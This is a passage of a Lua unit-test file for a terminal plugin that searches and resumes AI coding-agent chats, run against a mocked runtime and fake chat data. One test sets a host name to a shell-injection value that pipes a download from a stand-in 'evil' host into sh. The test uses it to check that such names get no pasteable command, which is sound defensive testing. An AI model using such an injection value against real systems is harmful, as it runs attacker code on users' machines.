-- Atuin: Resume against a fake Rex and a fake Atuin with 120 chats.
-- Run: lua tests/resume_unit.lua <repo root> <scratch dir>
local ROOT, SCRATCH = arg[1], arg[2]
package.path = ROOT .. "/lua/?.lua;" .. package.path

local passed = 0
local function check(name, cond, detail)
  if not cond then error("FAIL " .. name .. (detail ~= nil and (": " .. tostring(detail)) or ""), 0) end
  passed = passed + 1
  print("ok   " .. name)
end

-- Minimal JSON (the Rex runtime provides rex.json) --------------------------
local function encode(v)
  local t = type(v)
  if t == "nil" then return "null" end
  if t == "boolean" or t == "number" then return tostring(v) end
  if t == "string" then
    return '"' .. v:gsub('[%c"\\]', function(c)
      local map = { ['"'] = '\\"', ["\\"] = "\\\\", ["\n"] = "\\n", ["\t"] = "\\t", ["\r"] = "\\r" }
      return map[c] or string.format("\\u%04x", c:byte())
    end) .. '"'
  end
  if v[1] ~= nil or next(v) == nil then
    local parts = {}
    for _, x in ipairs(v) do parts[#parts + 1] = encode(x) end
    return "[" .. table.concat(parts, ",") .. "]"
  end
  local keys = {}
  for k in pairs(v) do keys[#keys + 1] = k end
  table.sort(keys)
  local parts = {}
  for _, k in ipairs(keys) do parts[#parts + 1] = encode(tostring(k)) .. ":" .. encode(v[k]) end
  return "{" .. table.concat(parts, ",") .. "}"
end

local function decode(s)
  local pos = 1
  local function ws() pos = s:find("[^%s]", pos) or #s + 1 end
  local value
  local function str()
    local out = {}
    pos = pos + 1
    while true do
      local c = s:sub(pos, pos)
      if c == "" then error("unterminated string") end
      if c == '"' then pos = pos + 1; break end
      if c == "\\" then
        local n = s:sub(pos + 1, pos + 1)
        local map = { n = "\n", t = "\t", r = "\r", ['"'] = '"', ["\\"] = "\\", ["/"] = "/" }
        if n == "u" then
          out[#out + 1] = string.char(tonumber(s:sub(pos + 2, pos + 5), 16) % 256)
          pos = pos + 6
        else
          out[#out + 1] = map[n]
          pos = pos + 2
        end
      else
        -- Copy the whole run up to the next quote or escape, not one byte at a time.
        local stop = s:find('["\\]', pos) or #s + 1
        out[#out + 1] = s:sub(pos, stop - 1)
        pos = stop
      end
    end
    return table.concat(out)
  end
  function value()
    ws()
    local c = s:sub(pos, pos)
    if c == "{" then
      local o = {}
      pos = pos + 1
      ws()
      if s:sub(pos, pos) == "}" then pos = pos + 1; return o end
      while true do
        ws()
        local k = str()
        ws(); pos = pos + 1 -- :
        o[k] = value()
        ws()
        local d = s:sub(pos, pos)
        pos = pos + 1
        if d == "}" then return o end
      end
    elseif c == "[" then
      local a = {}
      pos = pos + 1
      ws()
      if s:sub(pos, pos) == "]" then pos = pos + 1; return a end
      while true do
        a[#a + 1] = value()
        ws()
        local d = s:sub(pos, pos)
        pos = pos + 1
        if d == "]" then return a end
      end
    elseif c == '"' then
      return str()
    elseif s:sub(pos, pos + 3) == "true" then pos = pos + 4; return true
    elseif s:sub(pos, pos + 4) == "false" then pos = pos + 5; return false
    elseif s:sub(pos, pos + 3) == "null" then pos = pos + 4; return nil
    end
    local num = s:match("^-?%d+%.?%d*[eE]?[-+]?%d*", pos)
    if not num or num == "" then error("bad json at " .. pos .. ": " .. s:sub(pos, pos + 20)) end
    pos = pos + #num
    return tonumber(num)
  end
  return value()
end

-- Fake world ------------------------------------------------------------------
local HERE, ELSEWHERE = "host-here-0001", "host-away-0002"
local threads = {}
local function iso(minutes_ago)
  return os.date("!%Y-%m-%dT%H:%M:%SZ", os.time() - minutes_ago * 60)
end
for i = 1, 120 do
  threads[i] = {
    harness = ({ "opencode", "antigravity", "codex", "claude-code" })[i % 4 + 1],
    session_id = string.format("%08x-0000-4000-8000-%012d", 0x10000000 + i, i),
    atuin_id = string.format("01a2%028d", i),
    host = HERE,
    cwd = "/w/fleet/" .. i,
    title = "fleet chore " .. i,
    updated_at = iso(i * 30),
  }
end
local function set(i, fields)
  for k, v in pairs(fields) do threads[i][k] = v end
  return threads[i]
end
local OLD = set(100, { harness = "claude-code", title = "Ancient lighthouse refactor", cwd = "/w/last", start = "/w/start" })
local LIVE = set(3, { harness = "claude-code", title = "rex-composer release gates", cwd = "/w/plugins" })
local A = set(5, { harness = "claude-code", title = "Shared folder chat A", cwd = "/w/shared" })
local B = set(6, { harness = "codex", title = "Shared folder chat B", cwd = "/w/shared" })
local C1 = set(7, { harness = "claude-code", title = "First chat in reused pane", cwd = "/w/reuse" })
local C2 = set(8, { harness = "claude-code", title = "Second chat in reused pane", cwd = "/w/reuse" })
local AWAY = set(9, { harness = "opencode", host = ELSEWHERE, title = "Chief of staff on the mac", cwd = "/Users/me/x" })
local PROJ1 = set(10, { harness = "claude-code", title = "Project work one", cwd = "/w/proj" })
local PROJ2 = set(11, { harness = "claude-code", title = "Project work two", cwd = "/w/proj" })
local EXISTS = { ["/w/start"] = true, ["/w/plugins"] = true, ["/w/shared"] = true, ["/w/reuse"] = true, ["/w/proj"] = true, ["/w/pane"] = true }

-- Rex: sessions -> windows -> blocks, and what each block reports.
local session_view = {
  ["ses-1"] = {
    label = "rex-atuin-resume-debug",
    windows = {
      { window_id = "win-plugins", label = "Rex Plugins · AGY+CC", layers = { { blocks = { { block_id = "blk-live", label = "shell" } } } } },
      { window_id = "win-shared", label = "Window 1a2b3c4d", layers = { { blocks = { { block_id = "blk-A", label = "shell" }, { block_id = "blk-B", label = "shell" } } } } },
      { window_id = "win-reuse", label = "Old name", layers = { { blocks = { { block_id = "blk-R", label = "shell" } } } } },
      { window_id = "win-proj", label = "Window 9bb09cb4", layers = { { blocks = { { block_id = "blk-P", label = "shell" } } } } },
    },
  },
}
local records = {
  ["blk-live"] = { { command = { "claude", "--resume", LIVE.session_id }, cwd = "/w/plugins", chosen = true } },
  ["blk-A"] = { { command = { "claude", "--resume", A.session_id }, cwd = "/w/shared", chosen = true } },
  ["blk-R"] = { { command = { "claude", "--resume", C1.session_id }, cwd = "/w/reuse", chosen = true } },
}
-- Codex reports no resume record; its child processes carry CODEX_THREAD_ID.
local ps_out = "/usr/bin/git status REX_BLOCK=blk-B CODEX_THREAD_ID=" .. B.session_id .. " CLAUDE_CODE_SESSION_ID=outer\n"

local ps_fail = false
local unread_block, pane_program = nil, "claude"
local search_fail, shared_id = nil, nil

local calls = { pick = 0, focus = {}, split = {}, labels = {}, exec = {}, write = {} }
local focus_err
local pick_script = {}
local last_items

local function hay(t)
  return (table.concat({ t.title or "", t.session_id, t.atuin_id, t.cwd or "", t.harness }, " ")):lower()
end

local function exec(argv)
  calls.exec[#calls.exec + 1] = argv
  local a1, a2, a3 = argv[1], argv[2], argv[3]
  local function ok(out) return { ok = true, code = 0, stdout = out or "", stderr = "" } end
  if a1 == "/bin/sh" and a2 == "-c" and a3 == 'command -v "$1"' then return { ok = false, code = 1, stdout = "", stderr = "" } end
  if a1 == "/bin/sh" and a3:find("threads show", 1, true) then
    if shared_id == argv[6] then return ok("Error: " .. shared_id .. " names a thread in more than one agent; use its id\n") end
    for _, t in ipairs(threads) do
      if t.atuin_id == argv[6] or t.session_id == argv[6] then
        return ok(encode(t) .. "\n" .. encode({ role = "system" }) .. "\n" .. encode({ role = "user", cwd = t.start or t.cwd }) .. "\n")
      end
    end
    return ok("")
  end
  if a1 == "/bin/test" then return EXISTS[argv[3]] and ok() or { ok = false, code = 1, stdout = "", stderr = "" } end
  if a1 == "/bin/mkdir" then os.execute("mkdir -p '" .. argv[3] .. "'"); return ok() end
  if a1 == "/bin/ps" then
    if ps_fail then return { ok = false, code = 1, stdout = "", stderr = "ps: timed out" } end
    return ok(ps_out)
  end
  if a1 == "atuin-none" then return ok("[]") end
  if a2 == "threads" and a3 == "list" then
    local this_host, workspace, limit = false, nil, nil
    for i, x in ipairs(argv) do
      if x == "--this-host" then this_host = true end
      if x == "--workspace" then workspace = argv[i + 1] end
      if x == "--limit" then limit = tonumber(argv[i + 1]) end
    end
    local out = {}
    for _, t in ipairs(threads) do
      if (not this_host or t.host == HERE) and (not workspace or t.cwd == workspace) then out[#out + 1] = t end
    end
    table.sort(out, function(x, y) return x.updated_at > y.updated_at end)
    for i = #out, (limit or #out) + 1, -1 do out[i] = nil end
    return ok(encode(out))
  end
  if a2 == "threads" and a3 == "search" then
    if search_fail then return { ok = false, code = 1, stdout = "", stderr = search_fail } end
    local words, after = {}, false
    local harness, limit
    for i, x in ipairs(argv) do
      if not after and x == "--harness" then harness = argv[i + 1] end
      if not after and x == "--limit" then limit = tonumber(argv[i + 1]) end
      if after then words[#words + 1] = x:lower() elseif x == "--" then after = true end
    end
    local out = {}
    for _, t in ipairs(threads) do
      local h, all = hay(t), true
      for _, w in ipairs(words) do if not h:find(w, 1, true) then all = false end end
      if all and (not harness or t.harness == harness) and #out < limit then out[#out + 1] = { session = t } end
    end
    return ok(encode(out))
  end
  return ok("")
end

_G.rex = {
  exec = setmetatable({}, { __call = function(_, argv) return exec(argv) end }),
  json = { encode = encode, decode = decode },
  log = function() end,
  action = function() end,
  layout = { block = function(spec) return spec end },
  call = function(method, a)
    if method == "session.list" then return { sessions = { { session_id = "ses-1" } } } end
    if method == "session.view" then return session_view[a.session_id] end
    if method == "com.superlogical.terminal.program_resume_records" then
      if unread_block == a.block_id then return nil, "timeout" end
      return { records = records[a.block_id] or {} }
    end
    if method == "com.superlogical.terminal.process" then
      if unread_block == a.block_id then return nil, "timeout" end
      if a.block_id == "blk-P" then return { foreground = { cwd = "/w/proj", name = pane_program } } end
      return { foreground = { cwd = "/w/pane" } }
    end
    if method == "session.focus_block" then
      if focus_err then return nil, focus_err end
      calls.focus[#calls.focus + 1] = a.block_id
      return {}
    end
    if method == "com.superlogical.terminal.write" then calls.write[#calls.write + 1] = a.args.data; return {} end
    if method == "session.set_window_label" then calls.labels[#calls.labels + 1] = a; return {} end
    return {}
  end,
  session = {
    view = function(a) return session_view[a.session_id] end,
    new_split = function(spec) calls.split[#calls.split + 1] = spec.layout.options; return { block_ids = { "blk-new" } } end,
    new_window = function(spec) calls.split[#calls.split + 1] = spec.layout.options; return { block_ids = { "blk-new" } } end,
  },
  ui = {
    pick = function(spec)
      calls.pick = calls.pick + 1
      last_items = spec.items
      local nxt = table.remove(pick_script, 1)
      if nxt == nil then return nil, "cancelled" end
      if type(nxt) == "function" then return nxt(spec.items) end
      return nxt
    end,
    input = function() return nil, "cancelled" end,
  },
}

os.execute("mkdir -p '" .. SCRATCH .. "'")
-- Like the Rex runtime: no io.popen inside the plugin.
rawset(io, "popen", function() error("io.popen is not available in Rex", 2) end)
local LINKS = SCRATCH .. "/links.jsonl"
os.remove(LINKS)
local links = require("rex_atuin.links")
links.path = function() return LINKS end

local actions_spec = {}
rex.action = function(spec) actions_spec[spec.name] = spec end
local cfg = require("rex_atuin.config").merge({ chat_bin = false })
require("rex_atuin.actions").define(cfg)
local resume = actions_spec.atuin_threads.run
local ctx = { session_id = "ses-1", block_id = "blk-here" }
-- Set an option as init.lua would; each action re-applies synced overrides on top.
local function option(k, v) cfg[k], cfg._base[k] = v, v end

local function reset()
  calls.pick, calls.focus, calls.split, calls.labels, calls.write = 0, {}, {}, {}, {}
  pick_script, last_items = {}, nil
end
local function has_item(items, t)
  for _, it in ipairs(items or {}) do
    if it.id == t.session_id then return it end
  end
  return nil
end
local function cmdline(opts) return table.concat(opts.command or {}, " ") end

-- 1. A chat older than the newest 50 ---------------------------------------
reset()
resume(ctx, {})
check("default list reaches past the newest 50 chats", has_item(last_items, OLD) ~= nil)
reset()
resume(ctx, { query = "lighthouse refactor" })
check("title words find a chat older than the newest 50", has_item(last_items, OLD) ~= nil)

-- 2. The starting folder -----------------------------------------------------
reset()
local r2 = resume(ctx, { id = OLD.session_id })
check("resume runs in the chat's start folder, not Atuin's last folder", calls.split[1] and calls.split[1].cwd == "/w/start", calls.split[1] and calls.split[1].cwd)
check("resume drops Atuin's own cd and falls back to --as-is", cmdline(calls.split[1]):find("resume --print", 1, true) ~= nil and cmdline(calls.split[1]):find("--as-is", 1, true) ~= nil)
check("an ID goes straight to the chat, no picker", calls.pick == 0 and r2.thread_id == OLD.session_id)

-- 3. A chat that is still running -------------------------------------------
reset()
local r3 = resume(ctx, { query = LIVE.session_id:sub(1, 8) })
check("a running chat focuses its pane instead of opening a second copy", calls.focus[1] == "blk-live" and #calls.split == 0, r3 and r3.message)

-- 4. Search by title or by ID ----------------------------------------------
reset()
resume(ctx, { query = "composer release" })
local it4 = has_item(last_items, LIVE)
check("title words find the chat", it4 ~= nil)
reset()
resume(ctx, { query = OLD.atuin_id })
check("an exact Atuin ID resumes without a picker", calls.pick == 0 and #calls.split == 1)

-- 5. Differing names: Rex window name vs Atuin title -----------------------
reset()
resume(ctx, { query = "Rex Plugins" })
local it5 = has_item(last_items, LIVE)
check("the Rex window name finds the chat", it5 ~= nil)
check("the result shows the Atuin title and the Rex name", it5 and it5.title == LIVE.title and it5.subtitle:find("Rex: Rex Plugins · AGY+CC", 1, true) ~= nil, it5 and it5.subtitle)
check("searching the Atuin title shows the Rex name too", it4 and it4.subtitle:find("Rex: Rex Plugins", 1, true) ~= nil, it4 and it4.subtitle)

-- 6. Two chats in one folder -----------------------------------------------
reset()
resume(ctx, { id = A.session_id })
check("chat A in a shared folder focuses its own pane", calls.focus[1] == "blk-A")
reset()
resume(ctx, { id = B.session_id })
check("chat B (Codex, linked by CODEX_THREAD_ID) focuses its own pane", calls.focus[1] == "blk-B", calls.focus[1])
reset()
resume({ session_id = "ses-1", block_id = "blk-B" }, {})
check("the current pane shows its own chat, not its neighbour's", last_items[1] and last_items[1].id == B.session_id and last_items[1].subtitle:find("This pane", 1, true) ~= nil)

-- 7. A pane reused for a second chat ---------------------------------------
records["blk-R"] = { { command = { "claude", "--resume", C2.session_id }, cwd = "/w/reuse", chosen = true } }
session_view["ses-1"].windows[3].label = "New name"
reset()
resume(ctx, { query = "Old name" })
local it7 = has_item(last_items, C1)
check("the pane's old Rex name still finds the first chat after the pane moved on", it7 ~= nil and it7.subtitle:find("closed", 1, true) ~= nil, it7 and it7.subtitle)
reset()
resume(ctx, { id = C1.session_id })
check("the first chat resumes in a new pane, not the reused one", #calls.focus == 0 and #calls.split == 1)
reset()
resume(ctx, { id = C2.session_id })
check("the second chat focuses the reused pane", calls.focus[1] == "blk-R")
-- The pane goes back to the first chat: its old record is reused, earlier in the file.
records["blk-R"] = { { command = { "claude", "--resume", C1.session_id }, cwd = "/w/reuse", chosen = true } }
local back = resume({ session_id = "ses-1", block_id = "blk-R" }, { current = true })
check("a pane that returns to an earlier chat reports that chat exactly", back.thread_id == C1.session_id, back.thread_id)

-- No silent pick when the current chat's ID is unknown ----------------------
reset()
local pctx = { session_id = "ses-1", block_id = "blk-P" }
resume(pctx, {})
local likely, claims = 0, 0
for _, it in ipairs(last_items) do
  if it.title:find("^Likely this pane%?") then likely = likely + 1 end
  if (it.subtitle or ""):find("^This pane") then claims = claims + 1 end
end
check("no item claims to be this pane", claims == 0)
check("likely chats (same folder and agent) are offered, not picked", likely == 2 and calls.focus[1] == nil and #calls.split == 0)
local cur = resume(pctx, { current = true })
check("without a picker the likely chats are printed, newest first", cur.thread_id == nil and #cur.candidates == 2 and cur.candidates[1].thread_id == PROJ1.session_id and cur.candidates[2].thread_id == PROJ2.session_id)
local here = resume({ session_id = "ses-1", block_id = "blk-live" }, { current = true })
check("a linked pane reports its chat exactly", here.thread_id == LIVE.session_id)

-- Quick filters and combined words ------------------------------------------
reset()
resume(ctx, { query = "shared folder agent:codex" })
check("words combine with an agent filter", has_item(last_items, B) ~= nil and has_item(last_items, A) == nil)
reset()
resume(ctx, { open = true })
check("open now lists only chats with a live pane", has_item(last_items, LIVE) ~= nil and has_item(last_items, OLD) == nil)
reset()
resume(ctx, { query = "blk-live" })
check("a Rex block ID finds its chat", has_item(last_items, LIVE) ~= nil)

-- A chat from another machine is not resumed here ----------------------------
reset()
local r8 = resume(ctx, { id = AWAY.session_id })
check("another machine's chat is sent there, not resumed here", #calls.split == 0 and r8.message:find("atuin resume " .. AWAY.session_id, 1, true) ~= nil, r8.message)
check("without a real host name no made-up rex -S command is offered", r8.command == nil, r8.command)
AWAY.host_label = "mac-studio"
reset()
local r8b = resume(ctx, { id = AWAY.session_id })
check("with a real host name the handoff gives a rex -S command", #calls.split == 0 and r8b.command == "rex -S mac-studio run -- atuin resume " .. AWAY.session_id, r8b.command)
AWAY.host_label = "mac;curl evil|sh"
reset()
local r8c = resume(ctx, { id = AWAY.session_id })
check("a host name with shell characters gets no pasteable command", r8c.command == nil, r8c.command)
AWAY.host_label = nil

-- A chat that changed minutes ago with no linked pane may still be running ----
local FRESH = set(40, { harness = "claude-code", title = "Fresh unlinked chat", cwd = "/w/fresh", updated_at = iso(2) })
reset()
local r9 = resume(ctx, { id = FRESH.session_id })
check("a chat that may still be running is not resumed into a second copy", #calls.split == 0 and r9.message:find("as_is=true", 1, true) ~= nil, r9.message)
reset()
resume(ctx, { id = FRESH.session_id, as_is = true })
check("as_is=true resumes it anyway", #calls.split == 1)
FRESH.updated_at = iso(40 * 30)

-- A machine with no local threads looks its host up once, not once per row --
local chats_mod = require("rex_atuin.chats")
local ncfg = { atuin_bin = "atuin-none" }
local function this_host_calls()
  local n = 0
  for _, c in ipairs(calls.exec) do
    for _, x in ipairs(c) do if x == "--this-host" then n = n + 1 end end
  end
  return n
end
local before_lookups = this_host_calls()
for _ = 1, 5 do chats_mod.local_host(ncfg) end
check("no local threads: the host lookup runs once, not once per row", this_host_calls() - before_lookups == 1, this_host_calls() - before_lookups)

-- A live Rex window name, with no linked chat, offers its folder's chats as guesses
session_view["ses-1"].windows[4].label = "Harbor dashboard"
reset()
resume(ctx, { query = "harbor dashboard" })
local guessed = false
for _, it in ipairs(last_items or {}) do
  if it.id == PROJ1.session_id and (it.subtitle or ""):find("^guess: same folder as Rex window Harbor dashboard") then guessed = true end
end
check("a matching live Rex window offers its folder's chats, labelled as guesses", guessed)
-- A guess carries when and where the chat last ran, like any other row.
local guess_seen = PROJ1.updated_at
PROJ1.updated_at = iso(2)
reset()
pick_script = { PROJ1.session_id, "__same__" }
resume(ctx, { query = "harbor dashboard" })
check("a guessed chat that may still be running asks first", #calls.split == 0 and last_items[1].id == "fork", last_items[1].id)
PROJ1.updated_at, PROJ1.host = guess_seen, ELSEWHERE
reset()
pick_script = { PROJ1.session_id, "__same__" }
local gaway = resume(ctx, { query = "harbor dashboard" })
check("a guessed chat from another machine is not resumed here", #calls.split == 0 and gaway and gaway.host ~= nil, gaway and gaway.message)
PROJ1.host = HERE
option("search_rex_titles", false)
reset()
local r_off = resume(ctx, { query = "harbor dashboard" })
local any_guess = false
for _, it in ipairs(last_items or {}) do
  if (it.subtitle or ""):find("^guess:") then any_guess = true end
end
check("search_rex_titles = false offers no window guesses", not any_guess, r_off and r_off.message)
option("search_rex_titles", true)
session_view["ses-1"].windows[4].label = "Window 9bb09cb4"

-- A partial scan never marks a live chat closed ------------------------------
local srecs = {
  { block_id = "blk-x", chat_id = "chat-x", open = true, names = {} },
  { block_id = "blk-y", chat_id = "chat-y", open = true, names = {}, source = "env:CODEX_THREAD_ID" },
}
links.sweep({ records = srecs, blocks = {}, complete = false, save = false })
check("a sweep over a partial block list keeps open links open", srecs[1].open == true and srecs[2].open == true)
ps_fail = true
links.sweep({ records = srecs, blocks = { { block_id = "blk-y", session_id = "ses-1", records = {} } }, save = false })
ps_fail = false
check("a sweep that cannot read ps keeps that block's env link open", srecs[2].open == true)
links.sweep({ records = srecs, blocks = { { block_id = "blk-y", session_id = "ses-1", records = {} } }, save = false })
check("a complete sweep still closes links whose pane is gone", srecs[1].open == false and srecs[1].closed_at ~= nil)
local idle = { { block_id = "blk-z", chat_id = "chat-z", open = true, harness = "codex", names = {}, source = "env:CODEX_THREAD_ID" } }
links.sweep({ records = idle, blocks = { { block_id = "blk-z", session_id = "ses-1", records = {}, program = "codex" } }, save = false })
check("an idle Codex pane (no child carrying its ID) keeps its link open", idle[1].open == true)
links.sweep({ records = idle, blocks = { { block_id = "blk-z", session_id = "ses-1", records = {}, program = "bash" } }, save = false })
check("once the pane is back at a shell the link closes", idle[1].open == false)

-- The title-as-label setting is off by default and never renames a chosen name
-- blk-P's window has a generic label and one chat, so it would be renamed if on.
records["blk-P"] = { { command = { "claude", "--resume", PROJ1.session_id }, cwd = "/w/proj", chosen = true } }
reset()
resume(ctx, {})
check("labels are left alone by default", #calls.labels == 0)
option("title_as_rex_label", true)
reset()
resume(ctx, {})
local touched = {}
for _, l in ipairs(calls.labels) do touched[l.window_id] = l.label end
check("a generic label gets the chat title, a chosen one does not", touched["win-proj"] == PROJ1.title and touched["win-plugins"] == nil and touched["win-reuse"] == nil and touched["win-shared"] == nil)
option("title_as_rex_label", false)

-- The link file outlives the panes and other tools can read it --------------
local fh = io.open(LINKS)
local text = fh and fh:read("*a") or ""
if fh then fh:close() end
check("links.jsonl holds block -> chat links with names", text:find('"block_id":"blk-R"', 1, true) ~= nil and text:find("Old name", 1, true) ~= nil)

-- target=same_pane: the pane keeps its own folder, so the typed line must cd --------
reset()
local sp = resume(ctx, { id = OLD.session_id, target = "same_pane" })
check("same_pane resumes in the chat's start folder", sp.mode == "same_pane" and #calls.split == 0
  and calls.write[1]:find("cd -- '/w/start' && '/bin/sh'", 1, true) == 1 and calls.write[1]:sub(-1) == "\r", calls.write[1])
reset()
local pok, perr = pcall(resume, { session_id = "ses-1", block_id = "blk-P" }, { id = PROJ2.session_id, target = "same_pane" })
check("same_pane refuses a pane that runs an agent", not pok and #calls.write == 0 and tostring(perr):find("running claude", 1, true), perr)
pane_program = "bash"
resume({ session_id = "ses-1", block_id = "blk-P" }, { id = PROJ2.session_id, target = "same_pane" })
pane_program = "claude"
check("same_pane adds no cd when the pane is already there", calls.write[1]:find("'/bin/sh'", 1, true) == 1, calls.write[1])

-- Filters --------------------------------------------------------------------------
AWAY.host_label = "Andrews-MacBook"
reset()
resume(ctx, { host = "Andrews-MacBook" })
check("a host with capitals matches", has_item(last_items, AWAY) ~= nil and has_item(last_items, OLD) == nil)
reset()
pick_script = { "__host__", "Andrews-MacBook" }
resume(ctx, {})
check("picking a machine with capitals lists its chats", has_item(last_items, AWAY) ~= nil)
AWAY.host_label = nil
reset()
resume(ctx, { agent = "Claude" })
check("an agent alias with capitals matches", has_item(last_items, OLD) ~= nil and has_item(last_items, B) == nil)
local PI = set(20, { harness = "pi" })
local COPILOT = set(21, { harness = "copilot" })
reset()
resume(ctx, { agent = "pi" })
check("agent pi does not match copilot", has_item(last_items, PI) ~= nil and has_item(last_items, COPILOT) == nil)
reset()
resume(ctx, { closed = true })
check("closed leaves out chats with a live pane", has_item(last_items, OLD) ~= nil and has_item(last_items, LIVE) == nil)
reset()
resume(pctx, { here = true })
check("here leaves out other folders", has_item(last_items, PROJ2) ~= nil and has_item(last_items, OLD) == nil)

-- A busy machine has tens of thousands of chats: the first list is bounded ----------
local function last_list_limit()
  for i = #calls.exec, 1, -1 do
    local c = calls.exec[i]
    if c[2] == "threads" and c[3] == "list" and not table.concat(c, " "):find("--this-host", 1, true) then
      return table.concat(c, " "):match("%-%-limit (%d+)")
    end
  end
end
reset()
resume(ctx, {})
check("the unfiltered list asks Atuin for picker_rows chats only", last_list_limit() == "400", last_list_limit())
reset()
pick_script = { "__agent__" }
option("picker_rows", 5)
threads[1].parent = "p" -- dropped from the page, which must still count as full
resume(ctx, {})
threads[1].parent = nil
local agents = {}
for _, it in ipairs(last_items) do agents[it.id] = true end
check("Agent... offers agents from chats past the list's limit", agents.pi and agents.copilot)
option("picker_rows", 400)

-- A chat that may still be running, picked by hand -----------------------------------
FRESH.updated_at = iso(2)
reset()
pick_script = { FRESH.session_id, "__same__" }
resume(ctx, {})
check("picking a maybe-running chat asks first; cancelling starts nothing", #calls.split == 0 and last_items[1].id == "fork")
reset()
pick_script = { FRESH.session_id, "__same__", "resume" }
resume(ctx, {})
check("resume anyway starts it", #calls.split == 1 and cmdline(calls.split[1]):find("resume --print", 1, true) ~= nil)
reset()
pick_script = { FRESH.session_id, "__same__", "fork" }
resume(ctx, {})
check("fork starts a copy", #calls.split == 1 and cmdline(calls.split[1]):find("'--fork'", 1, true) ~= nil)
FRESH.updated_at = iso(40 * 30)

-- An open link whose pane can't be focused --------------------------------------------
focus_err = "block not found"
reset()
local lost = resume(ctx, { id = LIVE.session_id })
check("a pane that can't be focused is explained, not resumed", #calls.split == 0 and lost.message:find("block not found", 1, true) and lost.message:find("as_is=true", 1, true), lost.message)
focus_err = nil
reset()
resume(ctx, { id = LIVE.session_id, as_is = true })
check("as_is resumes a chat linked to an open pane", #calls.focus == 0 and #calls.split == 1)

-- An ID prefix several chats share ------------------------------------------------------
local many = resume(ctx, { id = "1000000" })
check("an ambiguous ID says how many chats match", many.message:find("chats have an ID starting with 1000000", 1, true) ~= nil, many.message)

-- Panes on another Rex server ------------------------------------------------------------
local function open_link(block_id)
  for _, rec in ipairs(links.load()) do
    if rec.block_id == block_id and rec.open then return true end
  end
  return false
end
local keep_view = session_view["ses-1"]
session_view["ses-1"] = { label = "remote", windows = {} }
resume({ session_id = "ses-1", block_id = "blk-far", server = "studio" }, { current = true })
check("a remote server's panes do not close this machine's links", open_link("blk-live"))
session_view["ses-1"] = keep_view

-- What a process entry runs ----------------------------------------------------------------
check("agent names come from argv0 or script, not a versioned executable or interpreter",
  links.program_name({ name = "antigravity.1798.old", argv0 = "agy" }) == "agy"
  and links.program_name({ name = "node", argv0 = "node", script = "/x/bin/codex.js" }) == "codex"
  and links.program_name({ name = "zsh", argv0 = "-zsh" }) == "zsh")

-- A server Codex left running still carries CODEX_THREAD_ID ----------------------------------
local left = { { block_id = "blk-B", chat_id = B.session_id, open = true, harness = "codex", names = {}, source = "env:CODEX_THREAD_ID" } }
links.sweep({ records = left, blocks = { { block_id = "blk-B", session_id = "ses-1", records = {}, program = "bash" } }, save = false })
check("a shell that may be running the agent keeps the link", left[1].open == true)
links.sweep({ records = left, blocks = { { block_id = "blk-B", session_id = "ses-1", records = {}, program = "bash", at_prompt = true } }, save = false })
check("a login shell at its prompt closes the link despite the leftover process", left[1].open == false)

-- Many old links for one Rex name --------------------------------------------------------------
local dead = {}
for i = 1, 300 do dead[i] = { block_id = "b" .. i, chat_id = "gone-" .. i, names = { "busy session" } } end
local function atuin_runs()
  local n = 0
  for _, c in ipairs(calls.exec) do
    if c[2] == "threads" or tostring(c[3]):find("threads show", 1, true) then n = n + 1 end
  end
  return n
end
local before_dead = atuin_runs()
chats_mod.find(cfg, "busy session", { links = dead })
local dead_runs = atuin_runs() - before_dead
check("300 dead links do not run atuin hundreds of times", dead_runs > 0 and dead_runs <= 45, dead_runs)

-- The link store --------------------------------------------------------------------------------
local store = SCRATCH .. "/store.jsonl"
local big = {}
for i = 1, 2001 do big[i] = { block_id = "b" .. i, chat_id = "c" .. i } end
assert(links.save(big, store))
local kept = links.load(store)
check("the store keeps the newest 2000 links", #kept == 2000 and kept[1].block_id == "b2" and kept[2000].block_id == "b2001")
big = {}
for i = 1, 2001 do big[i] = { block_id = "b" .. i, chat_id = "c" .. i, open = i == 1 } end
assert(links.save(big, store))
kept = links.load(store)
check("a full store drops a closed link before an open one",
  #kept == 2000 and kept[1].block_id == "b1" and kept[2].block_id == "b3" and kept[2000].block_id == "b2001", kept[1].block_id)
assert(links.save({ { block_id = "b1", chat_id = "c1", names = {} } }, store))
local real_load, loads = links.load, 0
links.load = function(p)
  local out = real_load(p)
  loads = loads + 1
  -- Another writer saves between this sweep's read and its own save.
  if loads == 1 then assert(links.save({ { block_id = "b1", chat_id = "c1", names = {} }, { block_id = "b2", chat_id = "c2", names = {} } }, p)) end
  return out
end
links.sweep({ path = store, blocks = {}, env_chats = {} })
links.load = real_load
check("a link another writer added during a sweep survives", #links.load(store) == 2)

-- Another session must be attached to be read -----------------------------------------------------
local real_call, attached, detached = rex.call, false, false
rex.call = function(method)
  if method == "session.list" then return { sessions = { { session_id = "ses-2" } } } end
  if method == "session.attach" then attached = true; return { view = { label = "two", windows = { { window_id = "w2", label = "x", layers = { { blocks = { { block_id = "blk-2" } } } } } } } } end
  if method == "session.detach" then attached, detached = false, true; return {} end
  if not attached then return nil, "stream is not attached to session" end
  if method == "com.superlogical.terminal.process" then return { foreground = { name = "bash", cwd = "/w/two" } } end
  return {}
end
local two, two_complete = links.blocks()
rex.call = real_call
check("other sessions are attached for the read, with their folder, then detached",
  two_complete and #two == 1 and two[1].cwd == "/w/two" and detached and not attached)

-- The `chat` helper --------------------------------------------------------------------------------
local chat_argv, chat_ok, chat_says = nil, true, nil
local ccfg = { atuin_bin = "atuin", chat_bin = "/x/chat", chat_days = 7 }
local real_exec = rex.exec
rex.exec = function(argv, o)
  for _, x in ipairs(argv) do
    if x == "/x/chat" then
      chat_argv = table.concat(argv, " ")
      if not chat_ok then return { ok = false, code = 1, stdout = "", stderr = "boom" } end
      if chat_says then return { ok = true, code = 0, stdout = chat_says, stderr = "" } end
      return { ok = true, code = 0, stdout = encode(OLD) .. "\n" .. encode(B) .. "\n", stderr = "" }
    end
  end
  return real_exec(argv, o)
end
local crow, csrc = chats_mod.find(ccfg, "foo agent:codex", { links = {} })
check("the chat helper gets the words and filters, and its ndjson is read",
  csrc == "chat" and chat_argv == "/x/chat list --days 7 --agent codex foo" and #crow == 1 and crow[1].session_id == B.session_id, chat_argv)
chats_mod.find(ccfg, "", { links = {}, cwd = "/w/start", filters = { here = true } })
check("the chat helper runs in the folder for is:here", chat_argv:find("rex-atuin /w/start /x/chat list --days 7 --here", 1, true) ~= nil, chat_argv)
-- `chat list <id>` prints the resume command instead of a list, and reads --words as its own flags.
chat_says = "cd -- /w && codex resume " .. B.session_id .. "\n"
crow, csrc = chats_mod.find(ccfg, B.session_id .. " agent:codex", { links = {} })
